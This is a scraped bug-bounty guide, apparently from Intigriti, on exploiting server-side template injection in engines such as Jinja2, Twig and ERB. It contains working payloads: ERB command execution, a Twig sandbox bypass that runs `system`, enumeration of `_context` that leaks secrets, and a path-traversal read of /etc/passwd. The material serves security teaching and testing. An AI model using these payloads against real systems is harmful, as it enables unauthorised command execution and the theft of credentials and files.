---
title: "SSTI: A complete guide to exploiting advanced server-side template injections"
author: blackbird-eu (Intigriti)
url: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti
date_published: 2025-06-15
date_scraped: 2026-11-28
platform: personal-blog
disclosed_report: none
bounty: not stated
vuln_class: ssti
---

<!-- Raw scraped text below (cookie boilerplate stripped). Candidate #05. Detection error-fuzzing, per-engine fingerprint, sandbox bypass via Twig block/map, custom-object enumeration + weaponization. -->

# Intigriti advanced SSTI guide

SSTI still common because devs struggle with input validation; hunters overlook it because IDENTIFICATION is hard in practice. Template engines: Python (Jinja2, Mako), PHP (Twig, Smarty), JS (EJS, Handlebars, Pug), Java (Thymeleaf, FreeMarker, Pebble), C# (Razor), Ruby (ERB, HAML, Slim).

## Detect - error-fuzzing
Force the engine to reveal itself by breaking its syntax. Send special chars that break template syntax (observe stack trace / error, only when errors aren't suppressed):
```
{ } $ # @ %) " ' | {{ }} ${ <% <%= %>
```
A stack trace (e.g. PHP Twig) confirms a possible injection point. Then move to identification by sending engine-specific payloads and observing which evaluate.

## Identify - per engine
- Jinja2 (Python): `{{7*7}}`->49, `{{7*'7'}}`->`7777777`.
- Twig (PHP): `{{7*7}}`->49, `{{7*'7'}}`->`49` (the discriminator vs Jinja2).
- ERB (Ruby): `<%= 7*7 %>`->49.
TIP: don't confuse SSTI with CSTI (AngularJS/VueJS) - CSTI evaluates client-side -> JS execution, different class.

## Exploit basic - ERB (Ruby)
Vulnerable code concatenates user input into the template. Payloads:
- `%><%=7*7` or just `7*7` -> 49 (break out of surrounding context with `%>` then open a new ERB expression).
- RCE: `%><%=`whoami`` -> `root`. (URL-encode special chars.)
- Blind verification: induce a time delay (sleep) or an outgoing TCP connection.

## Exploit advanced - sandboxed environments
When direct funcs (file read / system) are blocked, resort to: (a) internal pre-defined custom objects, or (b) chaining objects via native engine features. Twig sandbox bypass (direct `file_get_contents()`/`system()` blocked) using block + split + map:
```
{%block X%}whoamiINTIGRITIsystem{%endblock%}{%set y=block('X')|split('INTIGRITI')%}{{[y|first]|map(y|last)|join}}
```
Deconstruction: block `X` holds `whoami` + delimiter `INTIGRITI` + filter name `system`; `split` separates them; `{{[y|first]|map(y|last)|join}}` maps the command string through the `system` filter -> executes it. (Same shape as the YesWeHack Twig block payload.)

## Exploit advanced - leveraging internal objects
Enumerate developer-supplied template variables without source code using Twig's `_context`:
- `{{_context|keys|join(',')}}` -> lists all variable names (e.g. `files`, `secrets`).
- `secrets` = a global var holding env secrets: `{{secrets.MYSQL_PASSWD}}` leaks the DB password.
- `files` = a reference to a PHP class `FileAccessMgmt` with an insecure method: `{{files.get_style_sheet('../../../../../etc/passwd')}}` reads arbitrary files via path traversal.

## The repeatable fundamentals (any engine)
1. Enumerate the engine (probe syntax strings, observe responses).
2. Look up docs to enumerate global functions for system commands / file read / outbound TCP.
3. If direct calls are blocked (sandbox), enumerate and leverage imported packages, dependencies, and developer-supplied objects to escalate.
